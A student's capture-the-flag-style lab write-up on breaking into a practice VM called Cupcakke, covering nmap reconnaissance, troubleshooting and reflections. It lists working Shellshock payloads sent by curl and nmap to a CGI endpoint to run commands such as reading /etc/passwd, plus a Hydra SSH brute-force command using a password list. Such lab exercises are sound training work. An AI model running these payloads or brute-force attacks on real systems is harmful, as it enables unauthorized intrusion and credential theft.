# Activity 4.1
## Lab Description:
In this lab, we used passive recon to gather information to gain access to the VM Cupcakke, escalating privileges to retrieve text flags.

## Useful Commands:

* `nmap -p [PORT NUMBER] [IP ADDRESS]`:
* `nmap -F [IP ADDRESS]`:
* `nmap -sV -sC [IP ADDRESS]`:
* `nmap -sV -version-intensity 9 [IP ADDRESS]`:
* `nmap -A [IP ADDRESS]`:
* `sudo apt install python3-pip`:
* `sudo pip install nmaptocsv`:
* `TARGET=[IP ADDRESS] sudo nmap -sT -sV --tcp-ports=100 $TARGET -Pm -oG [TEXT FILE]`:
* `nmaptocsv -i [TEXT FILE] -d '.'`:
* `sudo nmap -sV -p [PORT NUMBER] --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ;  echo ; /usr/bin/whoami" [IP ADDRESS]"`:
* `sudo curl -H "User-Agent () { :; }; echo ; echo ; /bin/bash -c 'cat /etc/passwd'" bash -s :'' http://[IP ADDRESS]/cgi-bin/status`:
* `sudo curl -H "User-Agent () { :; }; echo ; echo ; /bin/bash -c 'cat /var/www/cgi-bin/status'" bash -s :'' http://[IP ADDRESS]/cgi-bin/status`:
* `sudo curl -H "User-Agent () { :; }; echo ; echo ; /bin/bash -c '/sbin/ifconfig'" bash -s :'' http://[IP ADDRESS]/cgi-bin/status`:
* `zcat [FILE] > [NEW FILE]`: Uses zcat to unzip a .gz file and extracts it to a new text file in the desire location
* `grep -i`: Case-insensitive search using grep
* `hydra -l [USERNAME] -P [TEXT FILE] [IP ADDRESS] -t 4 ssh`:
* `ssh [USERNAME]@[IP ADDRESS]`:
* `searchsploit [OS TYPE & VERSION]`: 

## Tips:
* Be careful when using git-filter! If you don't use it correctly, it will delete most of your Github.

## Reflection
When performing the shellshock exploit using curl, it was a lot different compared to using nmap for it. While I could easily get the passwd file at first with nmap, I couldn't do so with curl at some points. I had to research why I could not get the same results for running `cat /etc/passwd` with curl, and ended up using `/bin/bash -c` instead of `/bin/cat`, as well as double checking the IP. For using Hydra to get the correct password for one of the users for the targeted VM, I had to adjust my ssh_config file to allow it to perform SSH onto the system.

## Issues Encountered:
I had to redo parts of the lab as the IP address for the network and target were not the standard IP addresses as originally provided by the lab. When trying to do the shellshock exploit using curl, I kept encountering an issue where it would not echo the results of running the commands from the console of the targeted VM. I had to rewrite the command several times and use a different method of using `/bin/bash -c` to execute commands. It also took me time to realize that rockyou.txt.gz was on my own machine and not the target. Towards the end of my lab, I had accidentally deleted most of my local files for my Git repository on my VM, and I had to pull from the current commit that is available on the main branch.